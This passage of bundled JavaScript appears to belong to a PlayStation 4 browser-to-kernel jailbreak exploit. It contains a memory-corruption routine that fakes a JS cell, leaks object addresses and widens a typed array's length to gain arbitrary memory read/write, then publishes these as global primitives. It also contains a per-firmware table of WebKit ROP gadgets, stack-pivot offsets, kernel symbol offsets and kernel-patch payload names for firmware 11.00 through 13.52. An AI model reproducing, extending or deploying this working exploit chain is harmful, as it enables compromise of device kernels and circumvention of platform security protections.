    if (!profile2 || typeof profile2.vectorOffset !== "number" || typeof profile2.butterflyOffset !== "number" || typeof profile2.inlineSlotOffset !== "number") throw new TypeError("mem.promote: carrier has no layout profile");
    if (typeof fake.hostAddress !== "number" || !fake.validate(fake.hostAddress) || typeof fake.fakeAddress !== "number" || !fake.validate(fake.fakeAddress) || fake.fakeAddress - fake.hostAddress !== profile2.inlineSlotOffset) throw new TypeError("mem.promote: the fake cell's address is unusable (host=".concat(fake.hostAddress, " fake=").concat(fake.fakeAddress, ")"));
    var VECTOR_OFF = profile2.vectorOffset;
    var LENGTH_OFF = VECTOR_OFF + 8;
    var MODE_OFF = LENGTH_OFF + 4;
    var BUTTERFLY_OFF = profile2.butterflyOffset;
    pairStatus.vectorOffset = VECTOR_OFF;
    pairStatus.lengthOffset = LENGTH_OFF;
    pairStatus.modeOffset = MODE_OFF;
    pairStatus.butterflyOffset = BUTTERFLY_OFF;
    var committed = false;
    var rebound = false;
    try {
      note("PAIR-BEGIN", "window=".concat(fake.windowBytes, "-vector=+").concat(VECTOR_OFF, "-length=+").concat(LENGTH_OFF, "-mode=+").concat(MODE_OFF));
      var mainRecord = carrierHeaderCopy();
      var mainHomeVector = carrierHomeVector();
      if (!(mainRecord instanceof Uint8Array) || mainRecord.length < PAIR_HEADER_BYTES) throw new Error("mem.promote: core.js's carrier record is the wrong shape");
      var recordVector = low48At2(mainRecord, VECTOR_OFF);
      pairStatus.mainVector = toI64(mainHomeVector);
      pairStatus.mainRecordVector = toI64(recordVector);
      pairStatus.mainWindow = u32At(mainRecord, LENGTH_OFF);
      pairStatus.structureID = u32At(mainRecord, 0);
      note("PAIR-MAIN-RECORD", "home=0x".concat(pairStatus.mainVector.toString(), "-record=0x").concat(pairStatus.mainRecordVector.toString(), "-len=").concat(pairStatus.mainWindow, "-mode=").concat(mainRecord[MODE_OFF], "-sid=0x").concat((pairStatus.structureID >>> 0).toString(16)));
      if (recordVector !== mainHomeVector) throw new Error("mem.promote: profile.vectorOffset disagrees with the recorded home vector (record 0x".concat(pairStatus.mainRecordVector.toString(), " vs home 0x").concat(pairStatus.mainVector.toString(), ")"));
      if (!fake.validate(mainHomeVector) || mainHomeVector % 8 !== 0) throw new Error("mem.promote: the recorded home vector is implausible (0x".concat(pairStatus.mainVector.toString(), ")"));
      if (pairStatus.mainWindow !== fake.windowBytes) throw new Error("mem.promote: the record's m_length (".concat(pairStatus.mainWindow, ") is not the carrier window (").concat(fake.windowBytes, ") -- LENGTH_OFF does not hold on main"));
      mainView = fake.view;
      retained.push(mainView);
      if (!(mainView instanceof Uint8Array) || mainView.length !== fake.windowBytes || MAIN_IDENT_OFFSET + 8 > fake.windowBytes) throw new Error("mem.promote: the carrier's view is not what core.js described");
      pairStatus.fakeAddress = toI64(fake.fakeAddress);
      pairStatus.fakeButterfly = read8(fake.fakeAddress + BUTTERFLY_OFF);
      note("PAIR-FAKE-BUTTERFLY", "host=0x".concat(toI64(fake.hostAddress).toString(), "-fake=0x").concat(pairStatus.fakeAddress.toString(), "-butterfly=0x").concat(pairStatus.fakeButterfly.toString()));
      workerBuffer = new ArrayBuffer(WORKER_BUFFER_SIZE);
      workerView = new Uint8Array(workerBuffer);
      workerMirror = new Uint8Array(workerBuffer);
      retained.push(workerBuffer, workerView, workerMirror);
      workerMirror[0] = HOME_BYTE;
      for (var i = 0; i < 8; ++i) workerMirror[PAIR_IDENT_OFFSET + i] = workerMagic[i];
      if (workerView[0] !== HOME_BYTE) throw new Error("mem.promote: workerView does not alias workerMirror");
      for (var _i = 0; _i < 8; ++_i) mainView[MAIN_IDENT_OFFSET + _i] = mainMagic[_i];
      for (var _i2 = 0; _i2 < 8; ++_i2) {
        if (mainView[MAIN_IDENT_OFFSET + _i2] !== mainMagic[_i2]) throw new Error("mem.promote: main's magic did not read back through its own JS view -- the carrier is not at home");
      }
      var mainAddr = addrNumber(leakval(mainView));
      var workerAddr = addrNumber(leakval(workerView));
      pairStatus.mainAddress = toI64(mainAddr);
      pairStatus.workerAddress = toI64(workerAddr);
      note("PAIR-CELLS", "main=0x".concat(pairStatus.mainAddress.toString(), "-worker=0x").concat(pairStatus.workerAddress.toString()));
      if (mainAddr === workerAddr) throw new Error("mem.promote: main and worker leaked the same cell");
      if (mainAddr % 16 !== 0 || workerAddr % 16 !== 0) throw new Error("mem.promote: a leaked cell is not atom-aligned");
      var fromFakeSlot = read8(fake.fakeAddress + VECTOR_OFF);
      pairStatus.mainCellFromFakeSlot = fromFakeSlot;
      note("PAIR-MAIN-CELL", "fake-m_vector=0x".concat(fromFakeSlot.toString(), "-leakval=0x").concat(pairStatus.mainAddress.toString(), "-at=0x").concat(toI64(fake.fakeAddress + VECTOR_OFF).toString()));
      if (fromFakeSlot.low !== pairStatus.mainAddress.low || fromFakeSlot.hi !== pairStatus.mainAddress.hi) throw new Error("mem.promote: main CELL identity failed -- the fake cell's m_vector slot holds 0x".concat(fromFakeSlot.toString(), " but leakval(mainView) says 0x").concat(pairStatus.mainAddress.toString()));
      proveMagic(note, "main", "mainIdentity", mainHomeVector + MAIN_IDENT_OFFSET, mainMagic, "home=0x".concat(pairStatus.mainVector.toString(), "-cell=0x").concat(pairStatus.mainAddress.toString(), "-offset=+0x").concat(MAIN_IDENT_OFFSET.toString(16)));
      readInto(workerHeader, workerAddr, PAIR_HEADER_BYTES);
      var workerVector = low48At2(workerHeader, VECTOR_OFF);
      var workerButterfly = low48At2(workerHeader, BUTTERFLY_OFF);
      pairStatus.mode = workerHeader[MODE_OFF];
      pairStatus.workerWindow = u32At(workerHeader, LENGTH_OFF);
      pairStatus.workerVector = toI64(workerVector);
      pairStatus.workerButterfly = toI64(workerButterfly);
      note("PAIR-WORKER-HEADER", "sid=0x".concat(u32At(workerHeader, 0).toString(16), "-vector=0x").concat(pairStatus.workerVector.toString(), "-len=").concat(pairStatus.workerWindow, "-mode=").concat(pairStatus.mode, "-butterfly=0x").concat(pairStatus.workerButterfly.toString()));
      var gate = u32At(workerHeader, 0) === pairStatus.structureID && (workerHeader[7] === 0 || workerHeader[7] === 1) && pairStatus.workerWindow === WORKER_BUFFER_SIZE && workerHeader[MODE_OFF] === mainRecord[MODE_OFF] && workerHeader[MODE_OFF + 1] === 0 && workerHeader[MODE_OFF + 2] === 0 && workerHeader[MODE_OFF + 3] === 0 && canonical48(workerHeader, BUTTERFLY_OFF) && workerButterfly > 4294967296 && workerButterfly % 8 === 0 && canonical48(workerHeader, VECTOR_OFF) && fake.validate(workerVector) && workerVector % 8 === 0 && workerVector !== mainHomeVector;
      if (!gate) throw new Error("mem.promote: header gate failed worker-len=".concat(pairStatus.workerWindow, " worker-mode=").concat(workerHeader[MODE_OFF], " main-mode=").concat(mainRecord[MODE_OFF], " worker-sid=").concat(u32At(workerHeader, 0), " main-sid=").concat(pairStatus.structureID, " worker-vector=0x").concat(pairStatus.workerVector.toString(), " worker-butterfly=0x").concat(pairStatus.workerButterfly.toString(), " main-home=0x").concat(pairStatus.mainVector.toString()));
      proveMagic(note, "worker", "workerIdentity", workerVector + PAIR_IDENT_OFFSET, workerMagic, "vector=0x".concat(pairStatus.workerVector.toString(), "-cell=0x").concat(pairStatus.workerAddress.toString(), "-offset=+0x").concat(PAIR_IDENT_OFFSET.toString(16)));
      note("PAIR-IDENTITY", "main-cell=proved-main-buffer=proved-worker=proved");
      for (var _i3 = 0; _i3 < 8; ++_i3) workerOriginalVector[_i3] = workerHeader[VECTOR_OFF + _i3];
      for (var _i4 = 0; _i4 < 4; ++_i4) workerOriginalLength[_i4] = workerHeader[LENGTH_OFF + _i4];
      note("PAIR-COMMIT", "main=0x".concat(pairStatus.mainAddress.toString(), "-worker=0x").concat(pairStatus.workerAddress.toString(), "-next=aim-without-restore"));
      aimFor(workerAddr, PAIR_HEADER_BYTES);
      committed = true;
      pairStatus.committed = true;
      for (var _i5 = 0; _i5 < 4; ++_i5) mainView[LENGTH_OFF + _i5] = 255;
      pairStatus.workerLength = workerView.length;
      if (pairStatus.workerLength !== WORKER_LENGTH_MAX) throw new Error("mem.promote: the m_length write did not land -- worker.length reads ".concat(pairStatus.workerLength));
      if (workerMirror.length !== WORKER_BUFFER_SIZE) throw new Error("mem.promote: the mirror was widened too -- the write went somewhere structural, not to worker's m_length");
      if (workerView[0] !== HOME_BYTE) throw new Error("mem.promote: worker no longer sees its own buffer");
      if (mainView[MODE_OFF] !== workerHeader[MODE_OFF] || mainView[MODE_OFF + 1] !== 0 || mainView[MODE_OFF + 2] !== 0 || mainView[MODE_OFF + 3] !== 0) throw new Error("mem.promote: m_mode was disturbed by the widening");
      for (var _i6 = 0; _i6 < 8; ++_i6) {
        if (mainView[VECTOR_OFF + _i6] !== workerOriginalVector[_i6]) throw new Error("mem.promote: worker's m_vector moved during the widening");
      }
      note("PAIR-WIDENED", "length=0x".concat(WORKER_LENGTH_MAX.toString(16), "-mode=0x").concat(pairStatus.mode.toString(16)));
      pairVectorOffset = VECTOR_OFF;
      carrier = buildPairCarrier(fake);
      rebound = true;
      readInto(identityBytes2, workerVector + PAIR_IDENT_OFFSET, 8);
      if (!sameBytes2(identityBytes2, workerMagic, 8)) throw new Error("mem.promote: read through the pair returned ".concat(hexOf(identityBytes2, 8), ", expected ").concat(hexOf(workerMagic, 8)));
      write8(workerVector + PAIR_IDENT_OFFSET, new int64(218893066, 67305985));
      var back = [10, 11, 12, 13, 1, 2, 3, 4];
      for (var _i7 = 0; _i7 < 8; ++_i7) {
        if (workerMirror[PAIR_IDENT_OFFSET + _i7] !== back[_i7]) throw new Error("mem.promote: write through the pair failed at byte ".concat(_i7));
      }
      for (var _i8 = 0; _i8 < 8; ++_i8) workerMirror[PAIR_IDENT_OFFSET + _i8] = workerMagic[_i8];
      var workerAgain = addrNumber(leakval(workerView));
      pairStatus.leakvalAgrees = workerAgain === workerAddr;
      if (!pairStatus.leakvalAgrees) throw new Error("mem.promote: leakval through the pair disagrees (0x".concat(toI64(workerAgain).toString(), " vs 0x").concat(pairStatus.workerAddress.toString(), ")"));
      var mv = read8(mainAddr + VECTOR_OFF);
      if (mv.low !== pairStatus.workerAddress.low || mv.hi !== pairStatus.workerAddress.hi) throw new Error("mem.promote: main.m_vector reads 0x".concat(mv.toString(), ", expected worker's cell 0x").concat(pairStatus.workerAddress.toString()));
      if (read4(mainAddr + LENGTH_OFF) !== fake.windowBytes) throw new Error("mem.promote: main's own m_length was disturbed");
      note("PAIR-REPROVED", "main-m_vector=0x".concat(mv.toString(), "-leakval=0x").concat(toI64(workerAgain).toString()));
      note("PAIR-RELEASE", "next=release-fake-cell-and-debris");
      var rel = releaseFakeCell();
      pairStatus.released = rel.released;
      pairStatus.historyCleared = !!rel.historyCleared;
      if (!fakeCellReleased()) throw new Error("mem.promote: core.js did not release the fake cell");
      if (fake.assertHome() !== false) throw new Error("mem.promote: core.js's carrier still reports itself live");
      pairStatus.promoted = true;
      pairStatus.state = "pair";
      pairStatus.error = null;
      note("PAIR-UP", "main=0x".concat(pairStatus.mainAddress.toString(), "-worker=0x").concat(pairStatus.workerAddress.toString(), "-home=0x").concat(pairStatus.mainVector.toString(), "-mode=0x").concat(pairStatus.mode.toString(16), "-sid=0x").concat(pairStatus.structureID.toString(16), "-released=").concat(pairStatus.released.length, "-history-cleared=").concat(pairStatus.historyCleared));
      return pairStatus;
    } catch (error) {
      pairStatus.failedAt = pairStatus.stage;
      pairStatus.error = "".concat(error && error.name, ": ").concat(String(error && error.message));
      var clean = true;
      if (committed) {
        pairStatus.rolledBack = true;
        try {
          for (var _i9 = 0; _i9 < 8; ++_i9) mainView[VECTOR_OFF + _i9] = workerOriginalVector[_i9];
          for (var _i0 = 0; _i0 < 4; ++_i0) mainView[LENGTH_OFF + _i0] = workerOriginalLength[_i0];
        } catch (_unused16) {
          clean = false;
        }
        try {
          fake.restore();
        } catch (_unused17) {
          clean = false;
        }
        try {
          if (!(workerView.length === WORKER_BUFFER_SIZE && workerMirror.length === WORKER_BUFFER_SIZE && workerView[0] === HOME_BYTE && fake.assertHome() === true)) clean = false;
        } catch (_unused18) {
          clean = false;
        }
        pairStatus.rollbackClean = clean;
      }
      try {
        pairStatus.mainAtHome = fake.assertHome();
      } catch (_unused19) {
        pairStatus.mainAtHome = null;
      }
      pairStatus.promoted = false;
      pairStatus.fallback = true;
      pairStatus.state = committed && !clean ? "broken" : "fake";
      if (pairStatus.state === "broken") carrier = brokenCarrier(pairStatus.error);else if (rebound) carrier = fake;
      pairVectorOffset = -1;
      workerView = null;
      workerMirror = null;
      workerBuffer = null;
      mainView = null;
      note("PAIR-FALLBACK", "state=".concat(pairStatus.state, "-committed=").concat(committed, "-rollback-clean=").concat(pairStatus.rollbackClean, "-main-at-home=").concat(pairStatus.mainAtHome, "-at=").concat(pairStatus.failedAt, "-").concat(pairStatus.error));
      throw error;
    }
  }
  function installWindowP(c, options) {
    if (!c || typeof c.aim !== "function") throw new TypeError("mem: not a carrier");
    carrier = c;
    var prim = {
      read1: read1,
      read2: read2,
      read4: read4,
      read8: read8,
      write1: write1,
      write2: write2,
      write4: write4,
      write8: write8,
      leakval: leakval
    };
    globalThis.p = prim;
    var opts = options || {};
    if (opts.promote === false) {
      pairStatus.state = "disabled";
      pairStatus.stage = "disabled";
      pairStatus.error = "promotion disabled by the caller (negative control)";
      return prim;
    }
    try {
      promoteToRealPair(opts.onEvent);
    } catch (_unused20) {
      if (pairStatus.state === "broken") {
        globalThis.p = void 0;
        throw new Error("mem: the promotion failed AND its rollback did not verify -- window.p has been WITHDRAWN rather than published mis-aimed. failedAt=".concat(pairStatus.failedAt, " ").concat(pairStatus.error));
      }
    }
    return prim;
  }
  var carrier, WORKER_BUFFER_SIZE, PAIR_IDENT_OFFSET, MAIN_IDENT_OFFSET, PAIR_HEADER_BYTES, HOME_BYTE, WORKER_LENGTH_MAX, mainMagic, workerMagic, workerHeader, identityBytes2, workerOriginalVector, workerOriginalLength, pairScratch, pairScratchBytes, pairScratchWords, mainView, workerBuffer, workerView, workerMirror, pairVectorOffset, retained, pairStatus;
  var init_mem = __esm({
    "src/mem.js": function src_memJs() {
      init_int64();
      init_core();
      carrier = null;
      WORKER_BUFFER_SIZE = 256;
      PAIR_IDENT_OFFSET = 32;
      MAIN_IDENT_OFFSET = 64;
      PAIR_HEADER_BYTES = 32;
      HOME_BYTE = 60;
      WORKER_LENGTH_MAX = 4294967295;
      mainMagic = new Uint8Array([99, 158, 31, 41, 210, 132, 11, 92]);
      workerMagic = new Uint8Array([158, 55, 121, 185, 127, 74, 124, 21]);
      workerHeader = new Uint8Array(PAIR_HEADER_BYTES);
      identityBytes2 = new Uint8Array(8);
      workerOriginalVector = new Uint8Array(8);
      workerOriginalLength = new Uint8Array(4);
      pairScratch = new ArrayBuffer(8);
      pairScratchBytes = new Uint8Array(pairScratch);
      pairScratchWords = new Uint32Array(pairScratch);
      mainView = null;
      workerBuffer = null;
      workerView = null;
      workerMirror = null;
      pairVectorOffset = -1;
      retained = [];
      pairStatus = {
        state: "not-attempted",
        promoted: false,
        committed: false,
        rolledBack: false,
        rollbackClean: null,
        fallback: false,
        stage: "not-attempted",
        failedAt: null,
        error: null,
        vectorOffset: -1,
        lengthOffset: -1,
        modeOffset: -1,
        butterflyOffset: -1,
        mainAddress: null,
        mainVector: null,
        mainRecordVector: null,
        mainWindow: -1,
        mainCellFromFakeSlot: null,
        mainIdentity: null,
        mainAtHome: null,
        workerAddress: null,
        workerVector: null,
        workerButterfly: null,
        workerWindow: -1,
        workerLength: -1,
        workerIdentity: null,
        structureID: -1,
        mode: -1,
        leakvalAgrees: false,
        fakeAddress: null,
        fakeButterfly: null,
        released: []
      };
    }
  });
  function offsetsFor(uaString) {
    var m = (uaString || "").match(/PlayStation\s+4[\/ ](\d+)\.(\d+)/);
    if (!m) return {
      key: null,
      off: null
    };
    var key = m[1] + "." + parseInt(m[2], 16).toString(16).padStart(2, "0");
    return {
      key: key,
      off: PS4[key] || null
    };
  }
  var PS4;
  var init_ps4_offsets = __esm({
    "src/ps4_offsets.js": function src_ps4_offsetsJs() {
      PS4 = {
        "11.00": {
          fw_status: "state=proven step4q=90/0 reboot=0 kernel_rvas=5/5-vs-dump",
          k_idt_rsvd: 2958384,
          wk_expm1_builtin: 35209008,
          wk_JSFunction_m_function: 40,
          wk_CSSFontFace_vtable: 56785576,
          wk___imp___error: 57547880,
          k__error: 13168,
          wk___imp_strerror: 57547928,
          c_strerror: 68864,
          wk_POP_RDI_RET: 219040,
          wk_POP_RAX_RET: 321193,
          wk_MOV_RDI_RSI_30_CALL: 38645336,
          wk_POP_RAX_MOV_RAX_JMP_18: 18701651,
          wk_PUSH_RBP_MOV_RBP_RSP_10: 3086480,
          wk_MOV_RDI_RAX_8_CALL_20: 268929,
          wk_MOV_RDX_RAX_18_CALL_10: 9502694,
          wk_PUSH_RDX_POP_RSP_RET: 30171258,
          wk_MOV_QWORD_PTR_RDI_RAX_RET: 38875,
          wk_LEAVE_RET: 204701,
          wk_POP_RSI_RET: 149986,
          wk_POP_RDX_RET: 68881,
          wk_POP_RCX_RET: 464407,
          wk_POP_R8_RET: 938914,
          wk_POP_R9_RET: 6554529,
          pivot_view_sp: 24,
          wk_ArrayBuffer_m_impl: 16,
          wk_ArrayBuffer_m_contents_m_data: 16,
          k_getpid: 111232,
          k_scan_stage1: 262144,
          k_scan_stage2: 393216,
          k_evf_cv: 8372847,
          k_sysent_661: 17863504,
          k_jmp_rsi: 465441
        },
        "11.50": {
          fw_status: "state=proven step4q=90/0 reboot=0 webkit=step7-20/20-x2 kernel_rvas=untested-vs-dump kstr_residue=0x318",
          wk_expm1_builtin: 39353296,
          wk_JSFunction_m_function: 40,
          wk_POP_RDI_RET: 38031937,
          wk_POP_RSI_RET: 38812830,
          wk_POP_RDX_RET: 38599202,
          wk_POP_RCX_RET: 38567615,
          wk_POP_RAX_RET: 39145023,
          wk_POP_R8_RET: 37467325,
          wk_POP_R9_RET: 29543841,
          wk_LEAVE_RET: 37500816,
          wk_MOV_QWORD_PTR_RDI_RAX_RET: 38034714,
          wk_MOV_RDI_RSI_30_CALL: 43387384,
          wk_POP_RAX_MOV_RAX_JMP_18: 29932483,
          wk_PUSH_RBP_MOV_RBP_RSP_10: 23351920,
          wk_MOV_RDI_RAX_8_CALL_20: 31717269,
          wk_MOV_RDX_RAX_18_CALL_10: 31367530,
          wk_PUSH_RDX_POP_RSP_RET: 44818442,
          pivot_view_sp: 56,
          wk_ArrayBuffer_m_impl: 16,
          wk_ArrayBuffer_m_contents_m_data: 16,
          wk___imp___error: 63687832,
          k__error: 99264,
          wk___imp_pthread_create: 63691704,
          k_pthread_create: 41424,
          k_stubs: {
            3: 180592,
            4: 178384,
            5: 178544,
            6: 185888,
            20: 183152,
            23: 177904,
            24: 185824,
            25: 177360,
            30: 182736,
            54: 184304,
            92: 177744,
            97: 184400,
            98: 177648,
            104: 185216,
            105: 177296,
            106: 185472,
            118: 176880,
            135: 180864,
            240: 185536,
            331: 181936,
            432: 177424,
            466: 183408,
            487: 178816,
            488: 179472,
            538: 177200,
            539: 177392,
            544: 179888,
            545: 182832,
            632: 184464,
            633: 186432,
            662: 183472,
            663: 181216,
            664: 186176,
            666: 185664,
            669: 179696
          },
          k_scan_stage1: 262144,
          k_scan_stage2: 393216,
          k_evf_cv: 7881496,
          k_sysent_661: 17868640,
          k_jmp_rsi: 459989
        },
        "12.00": {
          fw_status: "state=UNTESTED-on-hardware webkit=offline-from-sprx anchor=findcaller-validated-on-11.50 kernel_rvas=verified-vs-kernel_1202.elf kpatch=10/10-sites-verified",
          k_idt_rsvd: 1842432,
          wk_expm1_builtin: 39342224,
          wk_JSFunction_m_function: 40,
          wk_POP_RDI_RET: 299055,
          wk_POP_RSI_RET: 69175,
          wk_POP_RDX_RET: 3962,
          wk_POP_RCX_RET: 343051,
          wk_POP_RAX_RET: 143187,
          wk_POP_R8_RET: 143186,
          wk_POP_R9_RET: 6338241,
          wk_LEAVE_RET: 71715,
          wk_MOV_QWORD_PTR_RDI_RAX_RET: 177611,
          wk_PUSH_RDX_POP_RSP_RET: 44806202,
          wk_MOV_RDI_RSI_30_CALL: 43375832,
          wk_POP_RAX_MOV_RAX_JMP_18: 9324659,
          wk_PUSH_RBP_MOV_RBP_RSP_10: 2645520,
          wk_MOV_RDI_RAX_8_CALL_20: 7109389,
          wk_MOV_RDX_RAX_18_CALL_10: 13860042,
          pivot_view_sp: 56,
          wk_ArrayBuffer_m_impl: 16,
          wk_ArrayBuffer_m_contents_m_data: 16,
          wk___imp___error: 63687752,
          k__error: 170432,
          wk___imp_pthread_create: 63691648,
          k_pthread_create: 151040,
          k_stubs: {
            3: 180576,
            4: 178368,
            5: 178528,
            6: 185872,
            20: 183136,
            23: 177888,
            24: 185808,
            25: 177344,
            30: 182720,
            54: 184288,
            92: 177728,
            97: 184384,
            98: 177632,
            104: 185200,
            105: 177280,
            106: 185456,
            118: 176864,
            135: 180848,
            240: 185520,
            331: 181920,
            432: 177408,
            466: 183392,
            487: 178800,
            488: 179456,
            538: 177184,
            539: 177376,
            544: 179872,
            545: 182816,
            632: 184448,
            633: 186416,
            662: 183456,
            663: 181200,
            664: 186160,
            666: 185648,
            669: 179680
          },
          k_scan_stage1: 262144,
          k_scan_stage2: 393216,
          k_evf_cv: 7882648,
          k_sysent_661: 17868640,
          k_jmp_rsi: 293681
        },
        "13.00": {
          fw_status: "state=proven step10=32/0-x3 reboot=0 webkit=step7-20/20 anchor=findcaller kernel_rvas=verified-on-hardware kpatch=1300.bin-10-sites-verified bug=poops",
          k_idt_rsvd: 1842496,
          wk_expm1_builtin: 39348352,
          wk_JSFunction_m_function: 40,
          wk_POP_RDI_RET: 377984,
          wk_POP_RSI_RET: 451678,
          wk_POP_RDX_RET: 1230266,
          wk_POP_RCX_RET: 113374,
          wk_POP_RAX_RET: 66820,
          wk_POP_R8_RET: 635665,
          wk_POP_R9_RET: 1953713,
          wk_LEAVE_RET: 99063,
          wk_MOV_QWORD_PTR_RDI_RAX_RET: 21643,
          wk_PUSH_RDX_POP_RSP_RET: 44813482,
          wk_MOV_RDI_RSI_30_CALL: 43383112,
          wk_POP_RAX_MOV_RAX_JMP_18: 31033827,
          wk_PUSH_RBP_MOV_RBP_RSP_10: 2472672,
          wk_MOV_RDI_RAX_8_CALL_20: 4850694,
          wk_MOV_RDX_RAX_18_CALL_10: 32258778,
          pivot_view_sp: 56,
          wk_ArrayBuffer_m_impl: 16,
          wk_ArrayBuffer_m_contents_m_data: 16,
          wk___imp___error: 63671496,
          k__error: 156704,
          wk___imp_pthread_create: 63675392,
          k_pthread_create: 65808,
          k_stubs: {
            3: 180592,
            4: 178384,
            5: 178544,
            6: 185888,
            20: 183152,
            23: 177904,
            24: 185824,
            25: 177360,
            30: 182736,
            54: 184304,
            92: 177744,
            97: 184400,
            98: 177648,
            104: 185216,
            105: 177296,
            106: 185472,
            118: 176880,
            135: 180864,
            240: 185536,
            331: 181936,
            432: 177424,
            466: 183408,
            487: 178816,
            488: 179472,
            538: 177200,
            539: 177392,
            544: 179888,
            545: 182832,
            632: 184464,
            633: 186432,
            662: 183472,
            663: 181216,
            664: 186176,
            666: 185664,
            669: 179696
          },
          k_scan_stage1: 262144,
          k_scan_stage2: 393216,
          k_kl_lock: 945184,
          k_evf_cv: 0,
          k_sysent_661: 17868640,
          k_jmp_rsi: 293681,
          payload: "kylian.bin",
          k_oid_kern_file: 27457696,
          k_oid_maxfilesperproc: 27457872,
          k_oid_maxprocperuid: 27507336,
          k_oid_maxfiles: 27457960,
          k_arg1_maxfilesperproc: 36488316,
          k_arg1_maxprocperuid: 36488312,
          k_arg1_maxfiles: 36488308,
          k_sysctl_handle_int: 4169872,
          k_prison0: 2764e4,
          k_rootvnode: 34827920,
          k_sysent: 17836912
        },
        "12.50": {
          fw_status: "state=UNTESTED-on-hardware webkit=addfw-from-decrypted-12.50-modules (15/15 gadgets, 35/35 stubs) anchor=findcaller-offline (self-check reproduces the known 11.50 and 12.00 anchors) kernel_rvas=asserted-by-supplied-table STILL-UNVERIFIED (no 12.50 kernel dump) but CORROBORATED: all three byte-verified in the 13.00 hardware dump AND in kernel_1202.elf at the identical RVAs, and 12.02<->13.00 share their first megabyte 96.7% at ZERO shift (11.00<->12.02 is 3.7%), so 12.50/12.52 sit between two builds whose low text does not move kpatch=1250.bin bug=poops",
          wk_expm1_builtin: 39342352,
          wk_JSFunction_m_function: 40,
          wk_POP_RDI_RET: 299055,
          wk_POP_RSI_RET: 69175,
          wk_POP_RDX_RET: 487914,
          wk_POP_RCX_RET: 384761,
          wk_POP_RAX_RET: 143187,
          wk_POP_R8_RET: 143186,
          wk_POP_R9_RET: 6338241,
          wk_LEAVE_RET: 490666,
          wk_MOV_QWORD_PTR_RDI_RAX_RET: 177611,
          wk_PUSH_RDX_POP_RSP_RET: 44806330,
          wk_MOV_RDI_RSI_30_CALL: 43375960,
          wk_POP_RAX_MOV_RAX_JMP_18: 9324659,
          wk_PUSH_RBP_MOV_RBP_RSP_10: 2645520,
          wk_MOV_RDI_RAX_8_CALL_20: 7109389,
          wk_MOV_RDX_RAX_18_CALL_10: 13860042,
          pivot_view_sp: 56,
          wk_ArrayBuffer_m_impl: 16,
          wk_ArrayBuffer_m_contents_m_data: 16,
          wk___imp___error: 63654984,
          k__error: 55760,
          wk___imp_pthread_create: 63658880,
          k_pthread_create: 146720,
          k_stubs: {
            3: 180576,
            4: 178368,
            5: 178528,
            6: 185872,
            20: 183136,
            23: 177888,
            24: 185808,
            25: 177344,
            30: 182720,
            54: 184288,
            92: 177728,
            97: 184384,
            98: 177632,
            104: 185200,
            105: 177280,
            106: 185456,
            118: 176864,
            135: 180848,
            240: 185520,
            331: 181920,
            432: 177408,
            466: 183392,
            487: 178800,
            488: 179456,
            538: 177184,
            539: 177376,
            544: 179872,
            545: 182816,
            632: 184448,
            633: 186416,
            662: 183456,
            663: 181200,
            664: 186160,
            666: 185648,
            669: 179680
          },
          k_scan_stage1: 262144,
          k_scan_stage2: 393216,
          k_evf_cv: 0,
          k_sysent_661: 17868640,
          k_jmp_rsi: 293681,
          k_kl_lock: 945184
        }
      };
      PS4["13.50"] = {
        fw_status: "state=663-JB-PROVEN-on-hw webkit=13.00-module libkernel=13.50-stubs kernel_rvas=MEASURED-from-kernel_1350.elf (kderive 16/16, adversarial 16/16 GO) kpatch=1350.bin-BUILT-10/10-neg-controls-pass-UNTESTED-on-hw payload=payload2.bin-PS4HEN(works<=13.52) bug=663",
        wk_expm1_builtin: 39348352,
        wk_JSFunction_m_function: 40,
        wk_POP_RDI_RET: 377984,
        wk_POP_RSI_RET: 451678,
        wk_POP_RDX_RET: 1230266,
        wk_POP_RCX_RET: 113374,
        wk_POP_RAX_RET: 66820,
        wk_POP_R8_RET: 635665,
        wk_POP_R9_RET: 1953713,
        wk_LEAVE_RET: 99063,
        wk_MOV_QWORD_PTR_RDI_RAX_RET: 21643,
        wk_PUSH_RDX_POP_RSP_RET: 44813482,
        wk_MOV_RDI_RSI_30_CALL: 43383112,
        wk_POP_RAX_MOV_RAX_JMP_18: 31033827,
        wk_PUSH_RBP_MOV_RBP_RSP_10: 2472672,
        wk_MOV_RDI_RAX_8_CALL_20: 4850694,
        wk_MOV_RDX_RAX_18_CALL_10: 32258778,
        pivot_view_sp: 56,
        wk_ArrayBuffer_m_impl: 16,
        wk_ArrayBuffer_m_contents_m_data: 16,
        wk___imp___error: 63671496,
        k__error: 106736,
        wk___imp_pthread_create: 63675392,
        k_pthread_create: 137104,
        k_stubs: {
          3: 180592,
          4: 178384,
          5: 178544,
          6: 185888,
          20: 183152,
          23: 177904,
          24: 185824,
          25: 177360,
          30: 182736,
          54: 184304,
          92: 177744,
          97: 184400,
          98: 177648,
          104: 185216,
          105: 177296,
          106: 185472,
          118: 176880,
          135: 180864,
          240: 185536,
          331: 181936,
          432: 177424,
          466: 183408,
          487: 178816,
          488: 179472,
          538: 177200,
          539: 177392,
          544: 179888,
          545: 182832,
          632: 184464,
          633: 186432,
          662: 183472,
          663: 181216,
          664: 186176,
          666: 185664,
          669: 179696
        },
        k_scan_stage1: 262144,
        k_scan_stage2: 393216,
        k_idt_rsvd: 1842528,
        k_sysctl_handle_int: 4170976,
        k_jmp_rsi: 293681,
        k_kl_lock: 945184,
        k_evf_cv: 7884312,
        k_sysent: 17836912,
        k_sysent_661: 17868640,
        k_oid_kern_file: 27457696,
        k_oid_maxfilesperproc: 27457872,
        k_oid_maxprocperuid: 27507336,
        k_oid_maxfiles: 27457960,
        k_arg1_maxfilesperproc: 36488316,
        k_arg1_maxprocperuid: 36488312,
        k_arg1_maxfiles: 36488308,
        k_prison0: 2764e4,
        k_rootvnode: 34827920,
        kpatch: "1350.bin",
        payload: "payload2.bin"
      };
      PS4["13.52"] = Object.assign({}, PS4["13.50"], {
        alias_of: "13.50",
        k_idt_rsvd: 1842688,
        k_oid_kern_file: 27457696,
        k_oid_maxfilesperproc: 27457872,
        k_oid_maxprocperuid: 27507336,
        k_oid_maxfiles: 27457960,
        k_arg1_maxfilesperproc: 36488316,
        k_arg1_maxprocperuid: 36488312,
        k_arg1_maxfiles: 36488308,
        k_sysctl_handle_int: 4172e3,
        k_prison0: 2764e4,
        k_rootvnode: 34827920,
        k_sysent: 17836912,
        k_sysent_661: 17868640,
        k_jmp_rsi: 317136,
        k_kl_lock: 945248,
        k_evf_cv: 7885352,
        kpatch: "1352.bin",
        payload: "kylian.bin",
